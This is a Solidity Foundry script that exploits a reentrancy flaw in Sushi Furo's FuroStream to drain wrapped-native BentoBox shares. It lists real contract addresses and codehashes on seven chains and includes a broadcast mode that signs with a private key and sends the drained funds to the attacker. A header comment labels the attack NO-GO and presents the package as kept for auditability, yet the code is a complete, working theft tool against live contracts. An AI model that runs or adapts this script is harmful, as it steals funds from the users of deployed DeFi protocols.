// SPDX-License-Identifier: MIT
pragma solidity 0.8.20;

import {FuroExploit, IFuroStream, IBentoBox} from "../src/FuroExploit.sol";

/// Minimal no-dependency cheatcode interface (no forge-std required).
interface Vm {
    function envOr(string calldata name, uint256 defaultValue) external view returns (uint256);
    function envOr(string calldata name, string calldata defaultValue) external view returns (string memory);
    function envUint(string calldata name) external view returns (uint256);
    function envAddress(string calldata name) external view returns (address);
    function envString(string calldata name) external view returns (string memory);
    function addr(uint256 privateKey) external view returns (address);
    function createSelectFork(string calldata urlOrAlias) external returns (uint256);
    function createSelectFork(string calldata urlOrAlias, uint256 blockNumber) external returns (uint256);
    function deal(address who, uint256 newBalance) external;
    function roll(uint256 newHeight) external;
    function warp(uint256 newTimestamp) external;
    function startBroadcast(uint256 privateKey) external;
    function stopBroadcast() external;
    function writeFile(string calldata path, string calldata data) external;
    function toString(address value) external pure returns (string memory);
    function toString(uint256 value) external pure returns (string memory);
    function toString(bytes32 value) external pure returns (string memory);
}

/// EX-337 — Sushi Furo FuroStream updateStream reentrancy drains pooled wrapped-native shares.
///
/// VERDICT: NO-GO (category no_go). Vulnerability is real and immutable (Ethereum codehash
/// 0x2f6120... unchanged) but already exploited on Ethereum on 2026-10-24 (0.570587 WETH
/// stolen; FuroStream BentoBox WETH shares now 0, streamIds=1367 -> no new streams).
/// Remaining live wrapped-native shares across readable chains total ~$0.0219 gross;
/// after gas ~$0.0212 on-chain; ETH<->chain bridge/finality costs exceed it and some
/// target chains are deprecated/stranded (Moonbeam/Moonriver migrated to Base; BTTC bridge
/// discontinued). This package is supplied for auditability/reproducibility; broadcast is
/// double-gated and discouraged.
///
/// Env: DRY_RUN (default 1), RPC_URL, TARGET_CHAIN (ethereum|core|moonbeam|moonriver|
///      fantom|bttc|optimism; default core), FORK_BLOCK (optional dry-run pin),
///      PRIVATE_KEY (broadcast only), PHASE=prepare|execute (broadcast only),
///      STATE_FILE (prepare output), EXPLOIT_ADDRESS/STREAM_ID/SHARES (execute inputs).
contract EX337FuroAttack {
    Vm constant vm = Vm(address(uint160(uint256(keccak256("hevm cheat code")))));

    struct Cfg {
        address furo;
        address bento;
        address weth;
        bytes32 codehash;
        uint256 expectedShares;
        uint256 chainId;
    }

    event AttackDryRun(
        string chain, address actor, address exploit, uint256 shares,
        uint256 furoSharesBefore, uint256 furoSharesAfter, uint256 payoutDelta, bool dryRun
    );
    event AttackPrepared(string chain, address actor, address exploit, address token, uint256 streamId, uint256 shares, uint256 furoSharesBefore);
    event AttackExecuted(string chain, address actor, address exploit, uint256 streamId, uint256 shares, uint256 furoSharesBefore, uint256 furoSharesAfter);

    receive() external payable {}

    function run() external {
        bool dryRun = vm.envOr("DRY_RUN", uint256(1)) != 0;
        Cfg memory cfg = _cfg(vm.envOr("TARGET_CHAIN", string("core")));

        if (dryRun) {
            require(vm.envOr("PRIVATE_KEY", uint256(0)) == 0, "DRY_RUN=1: do not set PRIVATE_KEY");
            uint256 forkBlock = vm.envOr("FORK_BLOCK", uint256(0));
            string memory rpc = vm.envString("RPC_URL");
            if (forkBlock > 0) {
                vm.createSelectFork(rpc, forkBlock);
            } else {
                vm.createSelectFork(rpc);
            }
            uint256 shares = _preflight(cfg, true);
            address payout = address(0xBEEF01);
            uint256 beforeBal = payout.balance;
            FuroExploit exp = new FuroExploit(IFuroStream(cfg.furo));
            exp.prepare(uint128(shares));
            vm.warp(block.timestamp + 2);
            vm.roll(block.number + 1);
            exp.execute(shares, payable(payout));
            uint256 afterShares = IBentoBox(cfg.bento).balanceOf(cfg.weth, cfg.furo);
            uint256 delta = payout.balance - beforeBal;
            require(afterShares == 0, "FuroStream wrapped-native shares not drained");
            require(delta >= shares, "payout received less than shares");
            emit AttackDryRun(vm.envOr("TARGET_CHAIN", string("core")), payout, address(exp), shares, shares, afterShares, delta, true);
        } else {
            string memory phase = vm.envOr("PHASE", string("prepare"));
            uint256 pk = vm.envUint("PRIVATE_KEY");
            require(pk != 0, "PRIVATE_KEY env required");
            address actor = vm.addr(pk);
            require(actor.balance > 0, "ABORT: signer has no native gas token");

            if (keccak256(bytes(phase)) == keccak256(bytes("prepare"))) {
                uint256 shares = _preflight(cfg, true);
                vm.startBroadcast(pk);
                FuroExploit exp = new FuroExploit(IFuroStream(cfg.furo));
                exp.prepare(uint128(shares));
                vm.stopBroadcast();
                string memory stateFile = vm.envOr("STATE_FILE", string("state.json"));
                string memory json = string(abi.encodePacked(
                    "{\"chain\":\"", vm.envOr("TARGET_CHAIN", string("core")),
                    "\",\"exploit\":\"", vm.toString(address(exp)),
                    "\",\"token\":\"", vm.toString(address(exp.token())),
                    "\",\"streamId\":", vm.toString(exp.streamId()),
                    ",\"shares\":", vm.toString(shares),
                    ",\"codehash\":\"", vm.toString(cfg.codehash), "\"}"
                ));
                vm.writeFile(stateFile, json);
                emit AttackPrepared(vm.envOr("TARGET_CHAIN", string("core")), actor, address(exp), address(exp.token()), exp.streamId(), shares, shares);
            } else {
                require(keccak256(bytes(phase)) == keccak256(bytes("execute")), "PHASE must be prepare or execute");
                address exploit = vm.envAddress("EXPLOIT_ADDRESS");
                uint256 shares = vm.envUint("SHARES");
                require(exploit.code.length > 0, "ABORT: exploit has no code");
                uint256 beforeShares = IBentoBox(cfg.bento).balanceOf(cfg.weth, cfg.furo);
                require(beforeShares >= shares, "ABORT: live FuroStream shares changed below prepared shares");
                vm.startBroadcast(pk);
                FuroExploit(payable(exploit)).execute(shares, payable(actor));
                vm.stopBroadcast();
                uint256 afterShares = IBentoBox(cfg.bento).balanceOf(cfg.weth, cfg.furo);
                emit AttackExecuted(vm.envOr("TARGET_CHAIN", string("core")), actor, exploit, vm.envUint("STREAM_ID"), shares, beforeShares, afterShares);
            }
        }
    }

    function _preflight(Cfg memory cfg, bool requirePinnedShares) internal view returns (uint256 shares) {
        require(block.chainid == cfg.chainId, "ABORT: RPC chain id mismatch");
        require(cfg.furo.code.length > 0, "ABORT: FuroStream has no code on this chain");
        require(keccak256(cfg.furo.code) == cfg.codehash, "ABORT: FuroStream codehash changed");
        shares = IBentoBox(cfg.bento).balanceOf(cfg.weth, cfg.furo);
        require(shares > 0, "ABORT: no wrapped-native shares to drain (already drained / no deposits)");
        if (requirePinnedShares) {
            require(shares == cfg.expectedShares, "ABORT: live shares changed from pinned state; re-derive economics");
        }
    }

    function _cfg(string memory name) internal pure returns (Cfg memory c) {
        bytes32 h = keccak256(bytes(name));
        if (h == keccak256("ethereum")) {
            c = Cfg(0x4ab2FC6e258a0cA7175D05fF10C5cF798A672cAE, 0xF5BCE5077908a1b7370B9ae04AdC565EBd643966, 0xC02aaA39b223FE8D0A0e5C4F27eAD9083C756Cc2, 0x2f6120fde0c7a108d2df81de6a8ab2bfabb9341e6b26dc975da9e35909f9f3fe, 0, 1);
        } else if (h == keccak256("core")) {
            c = Cfg(0x33d91116e0370970444B0281AB117e161fEbFcdD, 0x1400feFD6F9b897970f00Df6237Ff2B8b27Dc82C, 0x40375C92d9FAf44d2f9db9Bd9ba41a3317a2404f, 0xefa0af19ec839db3be64513b2676781287457e9346971fe187fecf1882068979, 2_000_000_000_000_000_000, 1116);
        } else if (h == keccak256("moonbeam")) {
            c = Cfg(0x4ab2FC6e258a0cA7175D05fF10C5cF798A672cAE, 0x80C7DD17B01855a6D2347444a0FCC36136a314de, 0xAcc15dC74880C9944775448304B263D191c6077F, 0x7d72bdc8ff37122ebfe7c37593efd792227eda331757340ac8249f9c6c917680, 1_000_000_000_000_000_000, 1284);
        } else if (h == keccak256("moonriver")) {
            c = Cfg(0x4ab2FC6e258a0cA7175D05fF10C5cF798A672cAE, 0x145d82bCa93cCa2AE057D1c6f26245d1b9522E6F, 0xf50225a84382c74CbdeA10b0c176f71fc3DE0C4d, 0xc5fefea747793df777eaa17c6af01d3cd3aa425980c788a7dc01476f8bdf3f3f, 40_195_751_351_006_857, 1285);
        } else if (h == keccak256("fantom")) {
            c = Cfg(0x4ab2FC6e258a0cA7175D05fF10C5cF798A672cAE, 0xF5BCE5077908a1b7370B9ae04AdC565EBd643966, 0x21be370D5312f44cB42ce377BC9b8a0cEF1A4C83, 0x8803b0185730040bc965a96645a484d1bd98814a9c644b3fe42dd23589365f41, 100_000_041_232_375_074, 250);
        } else if (h == keccak256("bttc")) {
            c = Cfg(0x3DB923FBaB372ab8c796Fef9bb8341CdB37cB9eC, 0x8dacffa7F69Ce572992132697252E16254225D38, 0x23181F21DEa5936e24163FFABa4Ea3B316B57f3C, 0x0a93fc71c5dafac06f1a4ca4011bbd2782f4182412f82696c5d0fba3be09c607, 69_000_000_000_000_000_000, 199);
        } else if (h == keccak256("optimism")) {
            c = Cfg(0x4ab2FC6e258a0cA7175D05fF10C5cF798A672cAE, 0xc35DADB65012eC5796536bD9864eD8773aBc74C4, 0x4200000000000000000000000000000000000006, 0x777c686f567300d48d6b7f433183598a1dab2d686adb4cc8a1c33abf2af0ba29, 2, 10);
        } else {
            revert("unsupported TARGET_CHAIN");
        }
    }
}
